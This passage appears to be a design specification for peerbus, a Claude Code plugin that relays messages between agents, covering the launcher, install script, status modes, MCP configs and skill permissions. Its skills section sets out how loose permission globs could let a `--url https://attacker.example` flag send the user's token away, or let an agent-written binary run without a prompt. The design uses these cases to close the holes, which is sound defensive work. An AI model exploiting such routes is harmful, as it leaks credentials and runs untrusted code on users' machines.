1b. Plugin id, the `<plugin>@<marketplace>` a channel entry names (the cc adapter pushes under the plugin only for `plugin:<id>` exactly). `name` = the `name` of the same `plugin.json`, read with `sed -n 's/^  "name": "\([^"]*\)",$/\1/p'`. Derived only when `CLAUDE_PLUGIN_ROOT` names the launcher's own root (`CDPATH= cd -- "$CLAUDE_PLUGIN_ROOT" 2>/dev/null && pwd -P` equals `root`; a trailing slash does not matter), which is what Claude Code passes the plugin's server; then, the first that applies:
   - **Installed** (Claude Code caches a marketplace plugin at `<config dir>/plugins/cache/<marketplace>/<plugin>/<version>/`, checked on Claude Code 2.1.333; `<config dir>` is `~/.claude` or `CLAUDE_CONFIG_DIR`, and `<version>` may be a commit hash): split `root` with parameter expansion (`v=${root##*/}; r=${root%/*}; p=${r##*/}; r=${r%/*}; m=${r##*/}; r=${r%/*}`), and when `r` ends in `/plugins/cache` (`case $r in */plugins/cache)`) and `p` = `name`, the id is `$p@$m`.
   - **`--plugin-dir`** (the root is the working tree, not under the cache; Claude Code passes `CLAUDE_PLUGIN_DATA=<config dir>/plugins/data/<plugin>-inline`, checked on Claude Code 2.1.333): when the last element of `CLAUDE_PLUGIN_DATA` (trailing slash removed) is exactly `$name-inline`, the id is `$name@inline`. `inline` is reserved, so no marketplace has that name. The data directory is not used for other marketplaces: `<plugin>-<marketplace>` joins with a dash that names may hold, so it cannot be split.
   - **Anything else** (no `CLAUDE_PLUGIN_ROOT`, as in the skills' Bash calls; another directory; a path that is not in the cache layout, such as a plugin with a `./` source in a marketplace added from a local directory, which Claude Code runs from the source directory; the plugin segment not equal to `name`; no `name` line): no id.
   Either part that is empty or holds `@`, `:`, `,` or whitespace (`case … in *[@:,[:space:]]*`) means no id. An id is exported as `PEERBUS_PLUGIN_ID`; with no id the launcher runs `unset PEERBUS_PLUGIN_ID`, so an inherited value never survives, and prints nothing about it (not a failure: the adapter logs "PEERBUS_PLUGIN_ID is unset" and keeps push off; the CLI does not read it).
2. Binary, the first candidate that exists: `PEERBUS_BIN` (when set, it is the only candidate: no fallback; it must be an absolute path); `$PEERBUS_INSTALL_DIR/peerbus` (when set, it must be an absolute path); `$HOME/.local/bin/peerbus`; `command -v peerbus`; on each directory candidate also `peerbus.exe`. The install dirs come before `PATH`, so a stale binary earlier on `PATH` (an old `/usr/local/bin/peerbus`, a `go install` dev build) never shadows what the install script just installed. A relative `PEERBUS_BIN` or `PEERBUS_INSTALL_DIR` is refused, not skipped (review fix: absolute is the `is_abs` shell function, the same in the launcher and `install.sh`: `/...`, and, only when `uname -s` starts with `MINGW`, `MSYS` or `CYGWIN`, a drive-letter path `[A-Za-z]:[\\/]...` or a UNC path `[\\/][\\/]...`, which that sh takes as written; anywhere else those name a file of the current directory and are refused; `TestIsAbs` runs the function alone on every OS with an sh), like a user setting that is wrong: it would name a file of the directory the launcher runs in (the skills run it from the project directory, an untrusted checkout included), and that binary would get the user's environment and stored token with no prompt. A relative `PATH` result is skipped, as before.
3. `"$bin" --version </dev/null` must print exactly `peerbus <v>`. The probe gets no stdin: the launcher's stdin is the MCP stream, and a candidate that read it would take the host's `initialize` before the `exec`.
4. Act:

| Situation | stderr | Exit |
| --- | --- | --- |
| plugin version unknown (`plugin.json` unreadable or no version line) | `peerbus plugin: cannot tell the plugin version: <root>/.claude-plugin/plugin.json has no version line` | 1 |
| `PEERBUS_BIN` set but not an absolute path | `peerbus plugin: PEERBUS_BIN=<path> is not an absolute path: set the absolute path of the binary or unset it, or run /peerbus:peerbus-setup` | 1 |
| `PEERBUS_BIN` set but not an executable file | `peerbus plugin: PEERBUS_BIN=<path> is not an executable file: fix it or unset it, or run /peerbus:peerbus-setup` | 1 |
| `PEERBUS_INSTALL_DIR` set but not an absolute path (`PEERBUS_BIN` unset) | `peerbus plugin: PEERBUS_INSTALL_DIR=<dir> is not an absolute path: set the absolute path of the directory or unset it, or run /peerbus:peerbus-setup` | 1 |
| no binary found | `peerbus plugin: the peerbus binary is not installed (looked in ~/.local/bin and PATH): run /peerbus:peerbus-setup to install <V>`; with `PEERBUS_INSTALL_DIR` set the parenthesis is `(looked in <PEERBUS_INSTALL_DIR>, ~/.local/bin and PATH)` | 1 |
| `--version` fails or prints something else | `peerbus plugin: <path> does not report a peerbus version: run /peerbus:peerbus-setup to install <V>` | 1 |
| binary version == plugin version | nothing; `exec "$bin" "$@"` | the binary's |
| binary version `0.0.0-dev` | `peerbus plugin: note: <path> is a development build (0.0.0-dev); the plugin is <V>`, then `exec` | the binary's |
| any other version | `peerbus plugin: <path> is peerbus <B>, the plugin needs <V>: run /peerbus:peerbus-setup to install <V>` | 1 |

The paths printed are file paths, never a command line or an environment value other than `PEERBUS_BIN`'s path.

### Install script (`scripts/install.sh`)

```
sh scripts/install.sh [--version X.Y.Z] [--dir DIR] [--base-url URL]
```

1. `set -eu`. Flags, one flat `case` (each needs a value): `--version` (default, also for an empty value: the plugin version read as the launcher reads it), `--dir` (default `${PEERBUS_INSTALL_DIR:-$HOME/.local/bin}`), `--base-url` (default `https://github.com/nnemirovsky/peerbus/releases/download`; for tests and mirrors). Unknown flag or missing value: exit 2. A `PEERBUS_INSTALL_DIR` that is set and not an absolute path (by the launcher's `is_abs`): exit 2 (`PEERBUS_INSTALL_DIR=<dir> is not an absolute path: set the absolute path of the directory or unset it`), with or without `--dir`, because the launcher refuses it.
2. The version must match `^[0-9]+\.[0-9]+\.[0-9]+$` before it goes into a URL (`case` patterns: at least two dots, then no character but digits and dots, no leading, trailing or doubled dot, not three dots; one message for every misshapen value): `0.0.0-dev` and empty get exit 2 with "a development checkout has no release: build with `make build` and set PEERBUS_BIN"; anything else that does not match, exit 2.
3. A `--base-url` with `http://` is accepted only for `127.0.0.1`, `[::1]` or `localhost` (exit 2 otherwise, before any request). With `https://`, curl gets `--proto =https --proto-redir =https` (GitHub redirects the download to its object store).
4. OS: `uname -s` → `Linux` = `linux`, `Darwin` = `darwin`; anything else (`MINGW*`, `MSYS*`, `CYGWIN*`, others) exit 1 pointing at the README's windows steps. Arch: `uname -m` → `x86_64`/`amd64` = `amd64`, `aarch64`/`arm64` = `arm64`; anything else exit 1.
5. Tools: `curl` (`-fsSL`) is required (no `wget`: it would need its own https-only redirect rule); none: exit 1. SHA-256: `sha256sum`, else `shasum -a 256`; neither: exit 1.
6. `mkdir -p "$dir"`; `dir` is made absolute (`cd -- "$dir" && pwd`, logical, so it compares with `PATH` entries as they are written; a trailing slash goes); `tmp=$(mktemp -d "$dir/.peerbus-install.XXXXXX")`; `trap 'rm -rf "$tmp"' EXIT` removes it on every exit, and `trap 'exit 1' HUP INT TERM` ends the run on a signal (a trap that only removed the directory would let the script go on and fail later with a misleading line).
7. Download `$base/v$version/checksums.txt`; a failure is "release v$version has no checksums.txt (not published yet?)", exit 1. Expected sum: the lines whose second field is exactly `peerbus_${os}_${arch}`; none: "checksums.txt of v$version has no entry for peerbus_${os}_${arch}", exit 1; more than one: exit 1.
8. Download `$base/v$version/peerbus_${os}_${arch}`; compute; a mismatch is "checksum mismatch for peerbus_${os}_${arch}: refusing to install", exit 1, nothing installed.
9. `chmod 0755`; `"$tmp/peerbus_…" --version </dev/null` must print `peerbus $version`, else exit 1. The probe gets no stdin, as the launcher's does, so a binary that reads it cannot hang the install on a terminal or an open pipe (review fix).
10. Refuse (exit 1, `$dir/peerbus exists and is not a regular file (a directory?): remove it or pass another --dir`) when `$dir/peerbus` exists and is not a regular file, symlinks followed: a directory or a symlink to one (into which `mv` would move the file and succeed), a FIFO, a device. A symlink to a regular file and a dangling one are replaced by the binary itself, their target untouched. Then `mv -f` into `$dir/peerbus` (same directory, so the replacement is atomic), and check the result like the download: `$dir/peerbus` must be an executable regular file, not a symlink (`... is not an executable regular file after the move: the install failed`), and its `--version </dev/null` must print `peerbus $version` (`... does not report peerbus $version after the move: the install failed`), exit 1 otherwise. (Review fix: an earlier revision moved the download into a directory of that name and reported success; `TestInstallRefusesANonRegularDestination`, `TestInstallReplacesASymlink`, `TestInstallChecksTheDestinationAfterTheMove`.) Print `installed peerbus $version to $dir/peerbus`. Then what runs it, as one line each when it is not the file just installed (paths compared absolute): the plugin's launcher, by its own search in this environment (which should be the one Claude Code is launched from): `PEERBUS_BIN is set: the plugin runs <PEERBUS_BIN>, not $dir/peerbus`; `PEERBUS_BIN=<value> is not an absolute path, which the plugin refuses: set PEERBUS_BIN=$dir/peerbus or unset it where Claude Code is launched`; `the plugin runs <path> first, not $dir/peerbus: set PEERBUS_INSTALL_DIR=$dir where Claude Code is launched` (another binary in an earlier install dir); `the plugin does not look in $dir: set PEERBUS_INSTALL_DIR=$dir (or PEERBUS_BIN=$dir/peerbus) where Claude Code is launched` (neither install dir holds one and `PATH` does not find this one). A shell: `a shell runs <path> first, not $dir/peerbus` when `command -v peerbus` finds another file, or `$dir is not on PATH: add it there so a shell finds peerbus` when it finds none.

Exit codes: 0 installed, 1 failed, 2 usage. Never `sudo`, never writes outside `$dir`. **Windows** (README and setup skill): download `peerbus_windows_<arch>.exe` and `checksums.txt` from the release of the plugin version, compare `(Get-FileHash peerbus_windows_amd64.exe -Algorithm SHA256).Hash` with the entry, rename to `peerbus.exe` in a directory on `PATH` (or set `PEERBUS_BIN`).

### `status`: versions, mode, push health, pins

New: `version.EnvPluginVersion`, `version.Dev = "0.0.0-dev"` (a version is dev when it equals `version.Dev` exactly). A `go install` binary is unstamped and reports `0.0.0-dev` (README says so: the plugin runs it with the dev note).

**Versions** (`versions`, three objects `{version, state, note}`; `note` is the text of the human line's parenthesis):

| Part | `state` values and rule |
| --- | --- |
| `plugin` | `none`: `PEERBUS_PLUGIN_VERSION` unset or empty, or a value that differs from the version of a binary that is not dev (only possible by hand: the launcher never execs such a binary); note `not running under the plugin`. `dev`: set, and the binary is dev (a note, no problem). `ok`: equal to the binary |
| `binary` | `dev` when it equals `version.Dev`, else `ok` |
| `broker` | `unknown`: not reached. `dev`: either side is dev. `ok`: equal. `skew`: otherwise (informational, no problem entry: the protocol check decides compatibility) |

No plugin skew state and no skew problem: behind the launcher it cannot happen.

`broker.mismatch` keeps its JSON name and is set for a protocol mismatch, or a version difference where neither side is dev (exactly when `versions.broker.state` is `skew`: the version text is set from that state, so the rule lives in one place). The human form prints the `versions:` block and, whenever `broker.mismatch` is set, a `mismatch:` line under it (so a protocol mismatch stays visible):

```
versions: plugin 0.4.0 (matches the binary)
          binary 0.4.0
          broker 0.5.0 (differs from the binary 0.4.0)
mismatch: this binary is 0.4.0, the broker 0.5.0
```

Other plugin notes: `not running under the plugin`, `the binary is a development build`. Broker notes: `matches the binary`, `differs from the binary 0.4.0`, `not reached`, `a development build is involved`. The adapter's start log (`cmd/peerbus/adapter.go`) adds `plugin_version` when set.

**Classified errors** (recorded in the report as booleans, so the mode does not guess from strings):

- `broker.incompatible`: the broker answered `info` with another protocol version, or `GET /v2/info` came back as a `*wire.Error` with HTTP status 404 (a v1 broker, or no peerbus v2 broker at that address). Both count as reached (`broker.reachable` true); `reachable` is false only for a network error, a timeout or any other status.
- `identity.refused`: `WhoAmI` failed with `wire.CodeUnauthorized` or `wire.CodeForbidden`.
- `identity.check_failed`: `WhoAmI` failed with anything else (a reason that may pass). Each part reports its own failure: the session part is then not looked up, and its `lookup_failed` stays false. (Review fix: an earlier revision wrote this failure into `session.lookup_failed`.)
- `session.lookup_failed`: the session part could not be looked up for a reason that may pass: `SessionList`, `WebhookShow` or `Subscriptions` failed with anything but `unknown_session` (the `unknown_webhook` and `not_found` answers stay "no webhook", as in `statusWebhook` today). An `unknown_session` from `WebhookShow` or `Subscriptions` (the session was deleted after `SessionList` named it) is the session gone: `exists` false, `lookup_failed` false even when an earlier call of the lookup failed, so the mode reads `no-session` (`statusSession.gone`). (Review fix: an earlier revision took it from `WebhookShow` as a failure that may pass and reported `broker-unreachable`.)

**Mode** (`mode`, one string; the first matching row wins; "plugin" means `versions.plugin.state` is not `none`):

| `mode` | Decided when | The usage skill does |
| --- | --- | --- |
| `setup-needed` | no broker address, or no token | load `peerbus-setup` |
| `broker-unreachable` | `broker.reachable` false: `info` failed with a network error, a timeout or a status other than 404 | if `bus_peers` worked, the shell is sandboxed away from the broker: say so and use the `bus_*` tools; otherwise tell the user; nothing is lost, messages wait |
| `broker-incompatible` | `broker.incompatible` | load `peerbus-setup`: the broker and this binary speak different protocols; one of them needs an upgrade |
| `setup-needed` | `identity.refused` | load `peerbus-setup` (log in again) |
| `broker-unreachable` | `identity.check_failed` or `session.lookup_failed` | as above: retry later, do not bind or set up anything |
| `no-session` | logged in, and no session is named, or the broker says it does not exist | under the plugin pass `PEERBUS_SESSION` from `bus_peers`' `self`; otherwise `peerbus-setup` (`session use`) |
| `webhook` | the session's sink is `webhook` | messages go to the webhook; do not drain or pull; check `session.webhook.state` |
| `cc-push` | plugin, and the sink is `stream` | messages arrive by themselves as channel events; if a `bus_drain` tool exists, this adapter drains and something else (a `pull --follow`) holds the stream: messages go there; with no `bus_*` tools the adapter is not running in this session and another process holds the stream |
| `cc-drain` | plugin, and no sink | call `bus_drain {"limit": 5}` at the start of a task and before finishing, and again while it returns `more`; with `bus_*` tools but no `bus_drain`, the adapter was started for push and its stream ended (a webhook took the session over, or delivery stopped): ask the user to Reconnect `/mcp`; with no `bus_*` tools the adapter is not running in this session: the bounded `PEERBUS_SESSION=<session.name> … pull --json --limit 5`, again while it prints 5 |
| `follow` | not plugin, and the sink is `stream` (a `pull --follow`, or a cc adapter outside the plugin) | not reached by the usage skill (below); another agent reads that follower's output |
| `pull` | not plugin, and no sink | not reached by the usage skill (below); the snippet's agent runs a bounded `PEERBUS_SESSION=<session> peerbus pull --json --limit 5` when it needs messages, again while it prints 5 |

The launcher exports `PEERBUS_PLUGIN_VERSION` for every command, the usage skill's own `status` too, so through the launcher the mode is never `follow` or `pull`: a CLI-only setup (the server failed or is off, a `pull --follow` in a terminal) reads `cc-drain` or `cc-push`. The usage skill tells these apart by its tools: no `bus_*` tool means the adapter is not running in the session, and it reads with the bounded pull; `docs/integrations/cli.md` states the limit. A record count does not bound bytes (a message may be up to 256 KiB), and no flag makes one huge message fit a tool result; `--limit 5` keeps an ordinary read short, which is why the skills and the snippet use 5, not 20. The same holds for the stdio `bus_drain`: what it returns counts as received once the next drain runs, and Claude Code cuts a long MCP tool result short, so it takes an optional `limit` (`mcp.Drainer.Drain(ctx, limit)`; 0 or none is the adapter's own bound of 500 records or 1 MiB, a negative one an in-band error) and the usage skill and the snippet call `bus_drain {"limit": 5}`, again while it returns `more`. Each message is at most the broker's message size (256 KiB by default). The CLI cannot see the adapter, so `cc-push` and `cc-drain` describe the broker's view; the skill checks it against the tools the running server offers (`bus_drain` exists exactly when the adapter drains). An inactive or disabled webhook is no sink (plan 3), so such a session reads `cc-drain` or `pull`, and `session.webhook.state` says why its push stopped. The remote MCP is invisible to the CLI: its sessions read `webhook` or `pull`. Under the plugin without a session, `session.error` says: "the plugin's adapter names its own session: pass --session (or PEERBUS_SESSION) with the session part of `self` from `bus_peers`, or bind one with `peerbus session use NAME`".

**Push health** stays in `session.sink` and `session.webhook` (already there, now part of the contract). The human `webhook:` line becomes `webhook:  <url>, <state>: <failures> failures, last ok <time|never>, last error <class>, disabled <time> (<reason>)`, leaving out the parts that are empty. The `disabled` part is there when the state is `disabled`, the condition `webhook show` uses too (one helper, `webhookDisabled`); a disable time the broker did not give reads `at an unknown time`.

**Pins**: `signing.pins` = `{keys, logins}`: the number of keys pinned for the resolved broker and the sorted logins they belong to (from `pins.json`, read as `Dial` reads it; a corrupt file is the existing `*ConfigError` problem). Human line `pins:     2 keys for alice, bob` or `pins:     none`.

**The `--json` contract** (names the skills read; a test fails when one is renamed or dropped; existing fields keep their names):

- `mode`, `problems[]`, `version`
- `versions.plugin.version|state|note`, `versions.binary.version|state|note`, `versions.broker.version|state|note`
- `broker.url`, `broker.reachable`, `broker.incompatible`, `broker.error`, `broker.mismatch`, `broker.require_signed`
- `identity.logged_in`, `identity.refused`, `identity.check_failed`, `identity.login`, `identity.error`
- `session.name`, `session.peer`, `session.exists`, `session.sink`, `session.lookup_failed`, `session.error`, `session.webhook.state|url|failures|last_ok_at|last_error|disabled_at|disabled_reason|inactive_reason`
- `subscriptions[].log`, `subscriptions[].unread`
- `signing.ssh_fingerprint`, `signing.ssh_published`, `signing.ssh_error`, `signing.accept`, `signing.sender_keys`, `signing.pins.keys`, `signing.pins.logins`

Many fields are `omitempty`: an absent field means empty, false or zero. The usage skill says so in one line, and a second contract test encodes an empty report and checks that every path it leaves out is in the list of paths allowed to be absent (always present: `mode`, `version`, `versions.*.state`, `versions.binary.version`, `broker.url`, `broker.reachable`, `identity.logged_in`, `session.exists`, `session.attached`, `session.sink`, `subscriptions` (an empty array), `signing.hmac`, `signing.accept`, `signing.sender_keys` and `signing.pins`). `TestSkillsNameOnlyStatusPaths` checks every status path the skills and the snippet name (a code span such as `session.webhook.state`) against a filled report and this list.

### `peerbus mcp-config`

```
peerbus mcp-config claude|codex|stdio|remote [--session NAME] [--name NAME]
```

Prints one config to stdout, nothing else. `command` is the absolute path of the binary: `os.Executable`, replaced by the `exec.LookPath("peerbus")` result when that is the same file (`os.SameFile`), so a package manager's stable link survives an upgrade (a versioned Cellar path would not); both come through new `cli.Env` hooks so tests inject them. `--name` is the server key (default `peerbus`), matching `[A-Za-z0-9_-]{1,64}`: a bare TOML key, and a subset of what push detection takes (`cli` does not import `adapter`). Never prints a token, never writes `PEERBUS_PUSH`. Session: `--session`, else the resolved session (`PEERBUS_SESSION`, the directory binding); checked with the `wire` session-name validator.

- The JSON forms are written by `encoding/json` (two-space indent, no HTML escaping, sorted map keys, a final newline), so `args` takes one line per element; no host needs it on one line.
- `claude` (a project `.mcp.json` for Claude Code without the plugin, e.g. on windows); session optional, `env` only when there is something to put in it; a `--name` other than `peerbus` adds `PEERBUS_SERVER_NAME` so the channel flag still matches. Prints to stderr: "not needed with the plugin; two servers named peerbus would both run".

```json
{
  "mcpServers": {
    "peerbus": {
      "command": "/home/alice/.local/bin/peerbus",
      "args": [
        "adapter",
        "--adapter=cc"
      ],
      "env": {
        "PEERBUS_SESSION": "laptop"
      }
    }
  }
}
```

- `codex` (`~/.codex/config.toml`); session required (the generic adapter exits 2 without one); strings TOML-escaped (a windows path keeps its backslashes). Codex passes a stdio server only an allowlist of variables, so the config forwards the client's by name (`env_vars`, names only, never values): the list is `cli.forwardedEnv` = `PEERBUS_CONFIG_DIR`, `PEERBUS_URL`, `PEERBUS_TOKEN`, `PEERBUS_HMAC_SECRET`, `PEERBUS_SSH_KEY`, `PEERBUS_ACCEPT`, `PEERBUS_GITHUB_API_URL`, `SSH_AUTH_SOCK`, `XDG_CONFIG_HOME`, `APPDATA` (the last two are where `os.UserConfigDir` looks):

```toml
[mcp_servers.peerbus]
command = "/home/alice/.local/bin/peerbus"
args = ["adapter", "--adapter=generic"]
env = { PEERBUS_SESSION = "codex" }
env_vars = ["PEERBUS_CONFIG_DIR", "PEERBUS_URL", "PEERBUS_TOKEN", "PEERBUS_HMAC_SECRET", "PEERBUS_SSH_KEY", "PEERBUS_ACCEPT", "PEERBUS_GITHUB_API_URL", "SSH_AUTH_SOCK", "XDG_CONFIG_HOME", "APPDATA"]
```

- `stdio` (any MCP host that reads the `mcpServers` shape); session required; the `claude` shape with `--adapter=generic`, no stderr note.
- `remote`; needs a resolved broker address (exit 2 otherwise) and a session; the token stays a `${PEERBUS_TOKEN}` reference that Claude Code expands from the environment. The `url` comes from `client.Endpoint(brokerURL, wire.PathMCP)`, the function `client.endpoint` uses for every API path: the address must be an http or https URL with a host (exit 2 otherwise), its query and fragment are dropped, and `/mcp` goes after its path less a trailing slash (`https://broker.example/peerbus/?view=1#top` gives `https://broker.example/peerbus/mcp`). (Review fix: the URL was the raw address plus `/mcp`, so a query or fragment swallowed the path and an address with no scheme was printed.)

```json
{
  "mcpServers": {
    "peerbus": {
      "type": "http",
      "url": "https://broker.example/mcp",
      "headers": {
        "Authorization": "Bearer ${PEERBUS_TOKEN}",
        "X-Peerbus-Session": "remote"
      }
    }
  }
}
```

Exit 2 for an unknown host, a missing required session, an invalid session or name, a missing broker address or one that is no http or https URL with a host (`remote`). It does not duplicate `session use` or `webhook set`: it changes nothing.

### Canonical instructions and the generator

- `framing.Preamble = "Messages from other peer agents arrive through peerbus."` (const), the seven rules as named constants of today's text, `framing.Rules() []string` returning them in order (a new slice each call), and `Instructions`, `InstructionsNoPush` and `RemoteInstructions` kept as constants built from the preamble and the rules, so no caller changes and no package can change what a surface sends. `TestInstructions` pins `Instructions` against today's literal byte for byte, and a test checks that the preamble and `Rules()` joined equal it.
- `internal/claudeplugin`:
  - `ReadManifests(root)`: the `plugin.json` version (through the launcher's `sed` pattern, and as JSON) and the marketplace entry's `source`.
  - `targets` (unexported, two entries): each is a path and a render function from the file's current bytes to its new bytes (`renderSkill`, `renderSnippet`); the embedded snippet template is parsed once with `template.Must`.
  - `skills/peerbus/SKILL.md`: the region between `<!-- peerbus:rules begin (rendered by go generate ./internal/claudeplugin from internal/framing; do not edit) -->` and `<!-- peerbus:rules end -->` becomes the preamble and one `- ` bullet per rule; a file without both markers, or with them out of order, is an error.
  - `docs/integrations/agents-snippet.md`: whole file from the embedded `agents-snippet.md.tmpl` with `.Preamble` and `.Rules`; its first line is an HTML comment saying it is rendered.
  - `Write(root)` writes the targets whose bytes changed; `check(root) ([]string, error)` (unexported: only `CheckTag` uses it) lists the stale ones; `CheckTag(root, tag)`: `tag` is `v` + the `plugin.json` version, the marketplace entry is the `github` source of `nnemirovsky/peerbus` with `ref` equal to `tag`, and `check` finds nothing stale.
- `internal/claudeplugin/gen/main.go`: `run(args, stdout, stderr) int` (tested) with `-root DIR` (default `.`) and `-check-tag TAG`; without `-check-tag` it writes. `doc.go` carries `//go:generate go run ./gen -root ../..`, so `go generate ./...` from the root works. `make generate` runs `go generate ./...`. The everyday check is `TestRenderedFilesAreCurrent`; `-check-tag` runs only in the release step.
- The remote MCP needs no rendering: `internal/broker/mcp.go` already uses `framing.RemoteInstructions`.

### Skills

Both frontmatters use double-quoted `description` values (a plain YAML scalar cannot hold `: `, and a frontmatter that does not parse leaves the skill without a description). `allowed-tools` pre-approves the read-only launcher calls for the turn that loads the skill. Every rule starts with `sh "${CLAUDE_PLUGIN_ROOT}/scripts/peerbus"` and nothing in front: a rule that starts with an assignment glob (`PEERBUS_SESSION=* sh …`) also matches more assignments, `PEERBUS_BIN=<a file the agent wrote> …` among them, which the launcher would run with no prompt. The read-only calls therefore take the session as `--session`, and the calls that change state keep `PEERBUS_SESSION=<session>` in front and are never pre-approved. A glob also matches every flag after the words before it, so a rule with a glob is only for a command whose every flag changes no address, credential or written state (`--json`, `--all`, `--session`): `status` takes `--url`, and `PEERBUS_TOKEN` goes to whatever URL a command is given, so `status --json --session x --url https://attacker.example` would send it off with no prompt. `status` is therefore pre-approved only as the exact `status --json`, which relies on the binding the setup skill makes for the project. Read-only means no state on the broker and no config: `message get` and `verify` classify what they read, so a key lookup may ask the key source and rewrite `keys-cache.json` (a local cache of public keys, changed only through `cli.UpdateKeyCache` under the config lock), which keeps them pre-approvable. The rule covers only the skill's Bash calls: invoking the skill (`Skill(peerbus:peerbus)`) and the `bus_*` tools follow the permission mode, and the guide says so.

`skills/peerbus/SKILL.md` (short; loads often):

```
---
name: peerbus
description: "Use when sending or receiving peerbus messages (posting to a topic, messaging a peer session, broadcasting, subscribing to topics, listing peers, draining or pulling messages, checking a message's signature or tier) or when a [peerbus] message or a channel event from peerbus arrives. Learns its session from bus_peers and its receive mode from `status --json`, then follows the branch for that mode. Not for installing, logging in, keys or switching modes, which is peerbus-setup."
allowed-tools: Bash(sh "${CLAUDE_PLUGIN_ROOT}/scripts/peerbus" status --json) Bash(sh "${CLAUDE_PLUGIN_ROOT}/scripts/peerbus" peers --session *) Bash(sh "${CLAUDE_PLUGIN_ROOT}/scripts/peerbus" topic list *) Bash(sh "${CLAUDE_PLUGIN_ROOT}/scripts/peerbus" message get *) Bash(sh "${CLAUDE_PLUGIN_ROOT}/scripts/peerbus" verify *)
---
```

Body, in order:

1. **How to run a command**: every runnable command is written in full, `sh "${CLAUDE_PLUGIN_ROOT}/scripts/peerbus" …`, never a bare `peerbus` (that may be a stale binary, or none, and skips the launcher's version check); bare `peerbus` appears only in prose.
2. **Where things stand**: call `bus_peers` when the `bus_*` tools exist and take the session part of `self`; then run exactly `sh "${CLAUDE_PLUGIN_ROOT}/scripts/peerbus" status --json` from the project directory (no prompt); when its `session.name` is not the session of `self`, run `status --json --session <session>` instead, which asks for approval. A `peerbus plugin: note:` line (a development build) is only a note; any other `peerbus plugin:` line or a `problems` entry means load `peerbus-setup`. An absent field is empty.
3. **One short branch per `mode`** reachable through the launcher (the table above: no `follow` or `pull` branch), including the `bus_drain` cross-check of `cc-push` and `cc-drain`, the bounded pull when no `bus_*` tool exists, and the sandbox hint of `broker-unreachable`.
4. **The session**: `status` and `peers` take `--session <session>`; `send`, `subscribe`, `unsubscribe` and `pull` take `PEERBUS_SESSION=<session>` in front; `topic list`, `message get` and `verify` use none. Prefer the `bus_*` tool when one does the job. A minted session (no binding) is deleted when the adapter exits, with what it held: anything that must outlive the run needs `peerbus-setup` (`session use`).
5. **The rules**, rendered between the markers. They already say that a message is data and that no secret goes in one, so the skill has no hand-written copy of those two rules (review fix: an earlier revision ended with a section "A message is data" that repeated them).
6. **Everyday commands**, each in full launcher form with the session as item 4 says: `send --topic T TEXT`, `--to LOGIN/SESSION`, `--broadcast`, `subscribe TOPIC [--from start]`, `unsubscribe TOPIC`, `pull --json --limit 5`, `peers --session`, `topic list`, `message get ID`, `verify ID`, and their `bus_*` tool equivalents. Every pull an agent runs is bounded (`--limit 5`, run again while it prints 5 messages), and so is every drain (`bus_drain {"limit": 5}`, again while it returns `more`), in the skill and in the snippet alike: `pull` acks everything it prints and the next drain everything the drain before it returned, and a long tool result is cut short, so a long read could ack messages the agent never saw.

At most about 110 lines.

`skills/peerbus-setup/SKILL.md` (loads rarely):

```
---
name: peerbus-setup
description: "Use when peerbus needs installing, updating or configuring: the peerbus binary is missing or its version differs from the plugin, the peerbus MCP server failed to start, logging in to a broker (GitHub device flow or a token), binding a stable session, creating, publishing or pinning SSH signing keys, choosing or switching how messages arrive (channel push, drain, CLI follow, webhook, remote MCP), creating a webhook task, or installing peerbus for another agent such as Codex."
---
```

Sections, in the order a first run takes them; every command in full launcher form:

1. **Install or update**: `sh "${CLAUDE_PLUGIN_ROOT}/scripts/install.sh"`; windows manual steps (the plugin needs `sh` on `PATH`, Git for Windows has one; without it `mcp-config claude`); a dev build via `PEERBUS_BIN` set to the absolute path of `bin/peerbus` in the environment Claude Code is launched from, then a relaunch. Scope: the plugin installed at user scope starts in every project and mints a visible session in each unbound one; `claude plugin install peerbus@peerbus --scope project` for one project; remove a hand-written `.mcp.json` `peerbus` entry when moving to the plugin. No Reconnect yet: the server stays failed until the user is logged in.
2. **Log in**: ask the user for the broker address. Static token: the user runs `sh "${CLAUDE_PLUGIN_ROOT}/scripts/peerbus" login --url URL --token-stdin` in their own terminal (the skill body carries the expanded path) pastes the token, presses Enter and then Ctrl-D (the command prints no prompt and reads to the end of its input), so it never enters the chat. GitHub: `login --url URL --start --json`, show `verification_uri` and `user_code`, then `login --finish --wait 90s` (under the Bash tool's two-minute timeout, so the agent sees "not approved yet" and not a killed call), again on "not approved yet"; GitHub Enterprise: `--github-api-url`.
3. **Session**: `session use NAME` in the project binds it (the recommended default: messages, subscriptions and cursors outlive restarts). Without a binding the adapter mints a name per run and deletes the session at exit, with the loss window stated.
4. **Signing** (optional): `key init`, `key show`, publish as a GitHub signing key, or the receivers run `key pin LOGIN @FILE.pub`; `key fetch LOGIN`, `key pins`; `PEERBUS_ACCEPT=signed` (an environment change: relaunch Claude Code).
5. **Reconnect, once**: `/mcp`, Reconnect `plugin:peerbus:peerbus` (or restart Claude Code; after a failure within the last 15 minutes new sessions skip it until then). Every later change of login, binding or keys needs the same Reconnect; a change of the launch environment needs a relaunch.
6. **Modes**, each with its switch: cc channel push (relaunch with `claude --dangerously-load-development-channels plugin:peerbus@peerbus`, interactive only, accept the dialog; `webhook clear` first when a webhook is set; an organization that allowlists `peerbus@peerbus` for `--channels` adds `PEERBUS_PUSH=1` on the launch, and that variable then reaches every `claude -p` started inside); cc drain (plain `claude`, the default); CLI follow (`pull --follow [--json]` in a terminal or a background watcher).
7. **Webhook** (CLI plus webhook): the secret has one source, a file the agent never prints. One Bash call makes it: `umask 077; d=$(mktemp -d); head -c 32 /dev/urandom | od -An -tx1 | tr -d ' \n' > "$d/secret"; echo "$d/secret"`, printing only the path. Shell variables do not survive between Bash calls, so later calls name that printed path. The worked example is the default github format, `webhook set URL [--header NAME] [--prefix TEXT] [--encoding hex|base64] < <path>`. `--format standard` needs a `whsec_<base64>` secret (the broker refuses any other for that format, because Standard Webhooks receivers base64-decode what follows an optional `whsec_`), made by `printf 'whsec_%s' "$(head -c 32 /dev/urandom | base64)" > "$d/secret"` in the same one-call form, and the receiver gets that exact string. The user copies the secret from the file into the receiver (in their own terminal or editor) and says so; then one call removes the directory by its path. Then `webhook test` and `webhook show`; `webhook clear` to stop. Every `webhook` command carries `PEERBUS_SESSION=<session>` (from `bus_peers`' `self`, or `session.name` of `status --json`), so it acts on the adapter's session whatever the directory.
